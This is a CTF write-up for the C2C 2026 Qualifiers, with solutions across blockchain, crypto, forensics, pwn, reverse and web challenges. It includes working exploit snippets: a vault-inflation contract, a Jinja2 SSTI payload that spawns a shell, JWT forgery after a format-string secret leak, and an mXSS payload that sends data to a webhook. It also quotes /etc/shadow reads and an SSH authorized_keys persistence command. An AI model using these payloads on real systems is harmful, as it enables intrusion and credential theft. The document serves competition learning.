# C2C 2026 Qualifiers Writeup

This is a writeup for the CTF event [C2C 2026 Qualifiers](https://ctftime.org/). The competition took place on February 14–16, 2026. Below are the challenges I solved, organized by category.

**Author:** Jayson C.L.  
**Date:** February 16, 2026

---

## Table of Contents

- [Blockchain](#blockchain)
  - [Convergence](#blockchainconvergence)
  - [Nexus](#blockchainnexus)
- [Crypto](#crypto)
  - [big guy](#cryptobig-guy)
- [Forensics](#forensics)
  - [dist-log](#forensicsdist-log)
  - [PCAP Network Forensics (react)](#forensicspcap-network-forensics)
- [Misc](#misc)
  - [Jinjail](#miscjinjail)
- [PWN](#pwn)
  - [sandboxed](#pwnsandboxed)
- [Reverse Engineering](#reverse-engineering)
  - [bunaken](#reversebunaken)
  - [The Soldier of God, Rick](#reversethe-soldier-of-god-rick)
- [Web](#web)
  - [CorpMail](#webcorpmail)
  - [Unsafe Notes](#webunsafe-notes)

---

## Blockchain

### Blockchain/Convergence

| | |
|---|---|
| **Challenge** | Convergence |
| **Category** | Blockchain / Smart Contract |
| **Points** | — |
| **Flag** | *(Retrieved from challenge endpoint)* |

#### Overview

The objective is to become "ascended" by calling the `transcend()` function in the Challenge contract. The challenge consists of two contracts: `Setup.sol` (registry/chronicle system with `bindPact()` and `sealDestiny()`) and `Challenge.sol` (contains the target `transcend()` function requiring 1000 ETH total essence).

#### Vulnerability

The `bindPact()` function validates each `SoulFragment` individually:

```solidity
require(fragments[i].essence <= 100 ether, "Essence too powerful for pact");
```

However, there is **no limit on the number of fragments**. Since `transcend()` only checks the **sum** of all fragment essences, we can simply use **10 fragments × 100 ETH = 1000 ETH** to meet the `TRANSCENDENCE_ESSENCE` requirement.

#### Exploit

1. **Register as seeker** via `challenge.registerSeeker()`
2. **Construct truth data** with 10 `SoulFragment`s of 100 ETH each, setting `invoker` and `witness` to our address
3. **Chronicle the data** via `setup.bindPact(truthData)`
4. **Call `transcend(truthData)`** — BPF check passes, essence check passes, we become ascended

```python
fragments = []
for i in range(10):
    fragments.append((
        account.address,             # vessel
        Web3.to_wei(100, 'ether'),   # essence (100 ETH)
        b''                          # resonance
    ))

truth_data = encode(
    ['(address,uint256,bytes)[]', 'bytes32', 'uint32', 'address', 'address'],
    [fragments, b'\x00' * 32, 0, account.address, account.address]
)

setup.functions.bindPact(truth_data).transact()
challenge.functions.transcend(truth_data).transact()
```

#### Proof

```
registerSeeker():  0xad53373a...
bindPact():        0x7b434c4d...
transcend():       0x32a5bc3f...
Result: ✅ isSolved() returns true
```

---

### Blockchain/Nexus

| | |
|---|---|
| **Challenge** | Nexus |
| **Category** | Blockchain |
| **Points** | — |
| **Flag** | `C2C{the_essence_of_nexus_is_donation_hahahaha}` |

#### Overview

Three contracts: `Setup.sol`, `Essence.sol` (ERC20), and `CrystalNexus.sol` (vault). The player starts with 10,000 ESS and must accumulate >20,250 ESS. Setup has 15,000 ESS to deposit via `conductRituals()`, which is **externally callable with no access control**.

#### Vulnerability — ERC4626 First-Depositor Inflation Attack

The `essenceTocrystal()` function uses integer division that rounds down:

```solidity
function essenceTocrystal(uint256 amount) public view returns (uint256) {
    return (amount * totalCrystals) / essence.balanceOf(address(this));
}
```

By being the first depositor and inflating the share price via direct donation, we can cause Setup's deposit to round down to **0 crystals** for 15,000 ESS.

#### Exploit

1. `attune(1)` — deposit 1 wei, get 1 crystal share
2. `transfer(6000 ESS)` directly to CrystalNexus (donation, no crystals minted)
3. Call `setup.conductRituals()` — Setup deposits 15,000 ESS but gets **0 crystals** due to rounding: `(6000e18 * 1) / 6001e18 = 0`
4. `dissolve(1)` — withdraw everything (~20,380 ESS after 2% friction)

```solidity
contract ExploitInflation {
    function exploit() external {
        essence.transferFrom(player, address(this), 10_000 ether);
        essence.approve(address(nexus), type(uint256).max);
        nexus.attune(1);                              // 1 crystal
        essence.transfer(address(nexus), 6_000 ether); // inflate
        setup.conductRituals();                        // Setup gets 0 crystals
        nexus.dissolve(1, player);                     // withdraw all
    }
}
```

#### Result

```
Player balance: 20,380 ESS > 20,250 threshold ✓
isSolved(): true
Flag: C2C{the_essence_of_nexus_is_donation_hahahaha}
```

---

## Crypto

### Crypto/big guy

| | |
|---|---|
| **Challenge** | big guy |
| **Category** | Crypto |
| **Points** | 184 |
| **Flag** | `C2C{759fe907-93bd-4196-b2f9-19eb0e82132393d7fbd5792a}` |

#### Overview

AES-CTR encryption server that splits the flag into FLAG1 and FLAG2. It generates `big_guy` (16 random bytes) and `pants = big_guy & 0x7F`. FLAG1 is encrypted with `IV = h(big_guy)`, FLAG2 with `IV = h(pants)`. The hint "pants ok" refers to SpongeBob SquarePants.

#### Vulnerabilities

1. **Shallow Copy Bug:** `req_pants = req` creates a reference, not a copy. After `req_big = req_pants.copy()`, masking `req_pants["iv"]` doesn't affect `req_big["iv"]`.
2. **ct_big printed BEFORE PANTS_IVS check:** We always get `ct_big` output even if the PANTS_IVS check fails.

#### Exploit Strategy

**Step 1 — Recover FLAG2:** Send `IV = pants`. If `big_guy` has ≥3 bytes ≥128, the plagiarism check against `BIG_IVS` passes. Since `ct_big` uses `h(pants)` (same IV as `flag2_ct`), same keystream → XOR to recover FLAG2.

**Step 2 — Recover FLAG1:** Reset repeatedly until `big_guy == pants` (all bytes <128, probability ~0.7% per reset, ~140 resets average). When this happens, `flag1_ct` and `flag2_ct` share the same keystream → two-time pad → recover FLAG1 using known FLAG2.

```python
# Step 1: keystream = ct_big XOR known_plaintext
# FLAG2 = flag2_ct XOR keystream

# Step 2: wait for big_guy == pants
# keystream = flag2_ct XOR FLAG2
# FLAG1 = flag1_ct XOR keystream
```

#### Result

```
FLAG1 = b'C2C{759fe907-93bd-4196-b2f'
FLAG2 = b'9-19eb0e82132393d7fbd5792a}'
FULL FLAG: C2C{759fe907-93bd-4196-b2f9-19eb0e82132393d7fbd5792a}
```

---

## Forensics

### Forensics/dist-log

| | |
|---|---|
| **Challenge** | dist-log |
| **Category** | Forensics / Log Analysis |
| **Points** | — |
| **Flag** | `C2C{7H15_15_V3rY_345Y_525127e2ae22}` |

#### Overview

Given `access.log` (3127 lines) and `error.log` (6236 lines) from an Apache/WordPress server. A TCP socket Q&A instance at `challenges.1pc.tf:40607` asks 9 forensic questions — all must be correct for the flag.

#### Attack Timeline Reconstruction

| Phase | Description |
|-------|-------------|
| 1 | Admin setup (IP: 182.8.97.244) — WordPress install, posts, Easy Quotes plugin |
| 2 | Attacker recon (IP: 219.75.27.16) — visits site, wp-login.php |
| 3 | Brute-force — 6 failed POST /wp-login.php (HTTP 200) |
| 4 | SQLi via Easy Quotes plugin (CVE-2025-26943) using sqlmap/1.10.1.21 |
| 5 | Data exfiltration — blind time-based SQLi extracting user_email, user_pass |
| 6 | Successful login at 13:12:49 (HTTP 302) |
| 7 | Defacement — post "hacked-lolll" |

#### Answers

| Q# | Question | Answer |
|----|----------|--------|
| 1 | Victim IP | `182.8.97.244` |
| 2 | Attacker IP | `219.75.27.16` |
| 3 | Login attempts | `6` |
| 4 | Affected plugin | `Easy Quotes` |
| 5 | CVE ID | `CVE-2025-26943` |
| 6 | Tool & version | `sqlmap/1.10.1.21` |
| 7 | Email obtained | `admin@daffainfo.com` |
| 8 | Password hash | `$wp$2y$10$vMTERqJh2IlhS.NZthNpRu/VWyhLWc0ZmTgbzIUcWxwNwXze44SqW` |
| 9 | Successful login time | `11/01/2026 13:12:49` |

The hardest part was reconstructing the email and password hash from blind SQLi logs. I parsed the `!=` (confirmation) queries from sqlmap's binary search to extract each character's ASCII value.

---

### Forensics/PCAP Network Forensics

| | |
|---|---|
| **Challenge** | PCAP Network Forensics |
| **Category** | Forensics / Network |
| **Points** | — |
| **Flag** | `C2C{r34C725h3Ll_f0r_7H3_W1n_ae933435ae88}` |

#### Overview

Given `network.pcap`. A TCP socket quiz server asks 10 questions about a multi-stage attack chain captured in the PCAP.

#### Attack Chain Identified

1. **Nmap SYN Scan** from 192.168.56.104 → 192.168.56.103
2. **Next.js RCE** via CVE-2025-55182 (prototype pollution `$B1337`)
3. **C2 agent download** via HTTPS (port 4433) — `a.py`
4. **TrevorC2** C2 communications via HTTP (port 80, fake Google page)
5. **Credential harvesting** — `cat /etc/passwd`, `cat /etc/shadow`
6. **SSH persistence** — `authorized_keys` injection

#### The Hardest Question — Q7: Encryption Key

This required **three stages**:

**Stage 1 — RSA Factorization:** The TLS certificate on port 4433 used RSA 1024-bit with primes very close together. Fermat's factorization method worked because p and q differed only in ~100 digits.

**Stage 2 — TLS 1.2 Decryption:** With the RSA private key, I decrypted the premaster secret from ClientKeyExchange. Critical discovery: both sides used **Extended Master Secret** (RFC 7627), changing the PRF computation to use `SHA384(handshake_messages)` instead of client/server randoms.

**Stage 3 — Deobfuscation of a.py:** The downloaded C2 agent had **32 layers** of obfuscation using the pattern `zlib.decompress(base64.b64decode(data[::-1]))`. After peeling all 32 layers, the source revealed: `CIPHER = "aa34042ac9c17b459b93c0d49c7124ea"`

#### Answers

| Q# | Answer |
|----|--------|
| 1 | Attacker: `192.168.56.104` |
| 2 | Victim: `192.168.56.103` |
| 3 | `nmap` |
| 4 | `CVE-2025-55182` |
| 5 | `echo 123` |
| 6 | `TrevorC2` |
| 7 | `aa34042ac9c17b459b93c0d49c7124ea` |
| 8 | `/etc/passwd` |
| 9 | `echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIP4L46b5SCsXlizakO+iXIr2pjQ48dryUiX1tCGbzEUZ kali@kali' > /home/daffainfo/.ssh/authorized_keys` |
| 10 | `T1098.004` |

---

## Misc

### Misc/Jinjail

| | |
|---|---|
| **Challenge** | Jinjail |
| **Category** | Miscellaneous |
| **Points** | — |
| **Flag** | `C2C{damnnn_i_love_numpy_ba4d59db6b9d}` |

#### Overview

Jinja2 SSTI sandbox escape with strict WAF restrictions:
- Blocklist: `fromfile`, `savetxt`, `load`, `array`, `eval`, `exec`, `+`, `-`, `/`, `\`, `|`, `"`, `'`
- Max 3 parentheses, 3 brackets, 3 braces, 10 commas
- Max 275 characters
- `numpy` available as global in the sandboxed environment

#### Solution

**Module chain:** `numpy.f2py.os.system()` provides access to the `os` module through numpy's f2py submodule.

**Quote bypass:** Use `dict(sh=1).popitem()[0]` to create the string `"sh"` without using any quote characters.

**Final payload (52 chars):**

```jinja2
{{numpy.f2py.os.system(dict(sh=1).popitem()[0])}}
```

This spawns `/bin/sh`. Then:

```bash
env
# GZCTF_FLAG=C2C{damnnn_i_love_numpy_ba4d59db6b9d}
```

---

## PWN

### PWN/sandboxed

| | |
|---|---|
| **Challenge** | sandboxed |
| **Category** | PWN |
| **Points** | 431 |
| **Flag** | `C2C{l_GU35S_THls_5anDb0x_lsN'T_tHAT_51Mpl3_S0_CongraTS_93bbbc71112e}` |

#### Overview

Shellcode execution inside a seccomp BPF sandbox. The sandbox restricts `execve` to only allow the original `argv[1]` pointer address. `clone/fork/vfork` are killed. The shellcode page is EXEC-only, RSP is zeroed, and the address leak from `printf()` is lost due to stdio buffering before `execve()`.

#### Key Insight

Seccomp BPF checks the **pointer value** (e.g., `0x7ffc12345d40`), not the **content** at that address. If we can discover the whitelisted address, we can `mmap(MAP_FIXED)` memory there and write `"/getflag\0"`.

#### Exploit Chain (single-stage shellcode, 688 bytes)

1. `mprotect(shellcode_page, RWX)` — make shellcode page writable
2. Setup RSP at shellcode page + 0xF80
3. `getppid()` → get parent PID (sandbox process is still alive via `waitpid`)
4. Build string `"/proc/<ppid>/stat"` in assembly
5. `open() + read()` → read parent's `/proc/<ppid>/stat`
6. Parse field #48 (`arg_start`) from stat output, add 10 to get `argv[1]` address
7. `mmap(MAP_FIXED)` at that address (page-aligned, 2 pages)
8. Write `"/getflag\0"` at the target address
9. `execve(target_addr, argv, NULL)` → BPF check passes → kernel reads `"/getflag"` → flag printed!

```
$ python exploit.py
[+] Shellcode size: 688 bytes
C2C{l_GU35S_THls_5anDb0x_lsN'T_tHAT_51Mpl3_S0_CongraTS_93bbbc71112e}
```

---

## Reverse Engineering

### Reverse/bunaken

| | |
|---|---|
| **Challenge** | bunaken |
| **Category** | Reverse Engineering |
| **Points** | 100 |
| **Flag** | `C2C{BUN_AwKward_ENcryption_compression_obfuscation}` |

#### Overview

Given a ~100MB ELF binary (`bunaken`, a Bun-compiled Node.js app) and `flag.txt.bunakencrypted` (Base64-encoded AES ciphertext). The challenge name hints at **Bunaken National Park** in **North Sulawesi**, Indonesia.

#### Solution

1. **String analysis** of the binary revealed obfuscated JavaScript with RC4 string encryption
2. **Deobfuscation** using RC4 with extracted keys:
   - `"lXNdTmoAgqS0pG"` + key `"rG]G"` → **`"sulawesi"`** (the AES key!)
   - `"nCknW4vfbtX+"` + key `"dHTh"` → `"AES-CBC"`
   - `"WOZcIKj+WONdMq"` + key `"$lpa"` → `"base64"`
3. **Decryption:** AES-128-CBC with key = `SHA256("sulawesi")[:16]`, IV = first 16 bytes of ciphertext

```javascript
const keyHash = crypto.createHash('sha256').update("sulawesi").digest();
const aesKey = keyHash.slice(0, 16);
const decipher = crypto.createDecipheriv('aes-128-cbc', aesKey, iv);
// FLAG: C2C{BUN_AwKward_ENcryption_compression_obfuscation}
```

---

### Reverse/The Soldier of God, Rick

| | |
|---|---|
| **Challenge** | The Soldier of God, Rick |
| **Category** | Reverse Engineering / Web |
| **Points** | 371 |
| **Flag** | `C2C{Rick_Soldier_Of_God_Never_Known_Defeat_371pts}` |

#### Overview

A statically-linked Go binary themed around Elden Ring's tutorial boss "Soldier of God, Rick". The binary runs a web service at `/fight` requiring a `secret` parameter.

#### Solution

1. **String extraction:** `strings -n 20 rick_soldier` revealed `"Rick, Soldier of God"` and a Base64 encoded string `dtfMQ3pQNrA2g6pjg5kq/Qalj...`
2. **Authentication:** POST to `/fight` with `secret=Rick, Soldier of God` → "Runes accepted"
3. **Flag decryption:** URL-safe Base64 decode → AES-256-ECB with key = `"Rick, Soldier of God"` padded to 32 bytes

```bash
curl -X POST http://challenges.1pc.tf:37323/fight \
  --data-urlencode "battle_cry=test" \
  --data-urlencode "secret=Rick, Soldier of God"
# → Runes accepted. Flag: C2C{Rick_Soldier_Of_God_Never_Known_Defeat_371pts}
```

---

## Web

### Web/CorpMail

| | |
|---|---|
| **Challenge** | CorpMail |
| **Category** | Web |
| **Points** | — |
| **Flag** | `C2C{f0rm4t_str1ng_l34k5_4nd_n0rm4l1z4t10n_09943f064565}` |

#### Overview

A Flask-based corporate email platform with JWT authentication and HAProxy frontend.

#### Attack Chain

1. **Register & Login** — create a normal account
2. **Format String Injection** — the signature field in settings uses Python format strings with access to the `app` object:
   ```
   Signature: {app.config[JWT_SECRET]}
   ```
   Leaked secret: `fe2cbbd652b4438a9b0a88b865b73dc75c08830c31bdb7973852f61311d09e74`
3. **JWT Forgery** — forge a token as `mike.wilson` (user_id=4, is_admin=0). Using `is_admin=0` avoids the `/admin` route blocked by HAProxy.
4. **Flag Retrieval** — access `/inbox` as mike.wilson → Email #5 ("Confidential: System Credentials") contains the flag.

```python
# Forge JWT
token = jwt.encode({"user_id": 4, "username": "mike.wilson", "is_admin": 0},
                   leaked_secret, algorithm="HS256")
# Access inbox → Email #5 → FLAG
```

---

### Web/Unsafe Notes

| | |
|---|---|
| **Challenge** | Unsafe Notes |
| **Category** | Web Exploitation (XSS) |
| **Points** | — |
| **Flag** | `C2C{you_are_right_it_is_indeed_very_unsafe_2132679f9959}` |

#### Overview

Notes platform with admin bot (Puppeteer). Uses `domiso@0.1.1` for client-side HTML sanitization. No CSRF protection.

#### Vulnerability — mXSS via `<noscript>` + `<style>`

The `<noscript>` element is parsed differently depending on the scripting context:
- **DOMParser (scripting OFF):** children parsed as normal HTML
- **innerHTML (scripting ON):** content treated as raw text

This parsing differential causes mutation XSS when combined with `<style>`:

```html
<noscript><style>a{}</noscript><img src=x onerror="PAYLOAD"></style></noscript>
```

After sanitization and re-serialization, the `</noscript>` inside the style's textContent terminates the noscript element, making the `<img onerror>` live HTML.

#### Exploit Chain

1. **Register & plant mXSS note** with the payload
2. **Open admin's notes in a named popup** — `window.open("http://localhost/", "adminWin")` while bot has admin session
3. **CSRF session swap** — switch bot's session to attacker's account (no CSRF tokens!)
4. **Navigate to app** — mXSS fires, reads admin's popup DOM via `window.open('', 'adminWin')`, exfiltrates flag to webhook

Mixed content bypass: `window.open()` and top-level navigations are exempt from mixed content restrictions that would block HTTP iframes in HTTPS pages.

```
webhook.site → flag=C2C{you_are_right_it_is_indeed_very_unsafe_2132679f9959}
```

---

## AI Usage Disclosure

All challenges were solved with AI assistance.

| Challenge | Model | Usage |
|-----------|-------|-------|
| Convergence | Claude 3.5 Sonnet, GPT-4 | Contract analysis, exploit code generation, ABI encoding debugging |
| Nexus | Claude 3.5 Sonnet (Copilot) | Identified first-depositor inflation pattern, exploit contract skeleton |
| big guy | Claude (Copilot) | Source code analysis, exploit script development |
| dist-log | Claude Sonnet 4 (Copilot) | Log analysis automation, blind SQLi data reconstruction scripts |
| PCAP Forensics | Claude (Copilot) | PCAP analysis scripts, TLS decryption, deobfuscation |
| Jinjail | Claude 3.5 Sonnet | Identified numpy.f2py.os chain and dict.popitem() bypass |
| sandboxed | — | Shellcode writing, procfs exploitation strategy |
| bunaken | GPT-4 (Copilot) | Binary analysis scripts, RC4 deobfuscation, AES decryption |
| Soldier of God | Claude 3.5 Sonnet, GPT-4 | String analysis, testing scripts, AES decryption |
| CorpMail | — | Format string injection, JWT forgery exploit |
| Unsafe Notes | — | mXSS payload crafting, exploit page development |

**Methodology:** AI was used to accelerate script development, identify vulnerability patterns, and generate boilerplate code. All critical decisions (vulnerability identification, attack strategy, verification) were made manually. AI output was iteratively tested, debugged, and corrected.

---

*This writeup was prepared for C2C 2026 Qualifiers.*  
*Author: Jayson C.L. | Date: February 16, 2026*
